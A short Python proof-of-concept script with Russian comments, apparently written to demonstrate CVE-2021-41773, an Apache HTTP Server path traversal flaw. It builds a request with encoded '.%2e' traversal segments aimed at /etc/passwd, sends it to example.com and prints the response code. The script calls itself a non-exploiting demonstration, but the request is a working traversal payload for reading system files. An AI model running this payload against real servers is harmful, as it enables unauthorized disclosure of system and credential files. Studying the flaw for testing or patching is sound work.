import requests

# демонстрационный пример для CVE-2021-41773
base_url = "https://example.com"
test_path = "/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/passwd"
url = base_url + test_path

print("Делаю демонстрационный запрос")
print("CVE: CVE-2021-41773")
print("Адрес:", url)
print()

try:
    response = requests.get(url, timeout=5)
    print("Код ответа:", response.status_code)
    print("Это только пример PoC без реальной эксплуатации")
except requests.exceptions.RequestException as e:
    print("Ошибка при запросе:")
    print(e)
    print("Но сам пример URL сформирован")
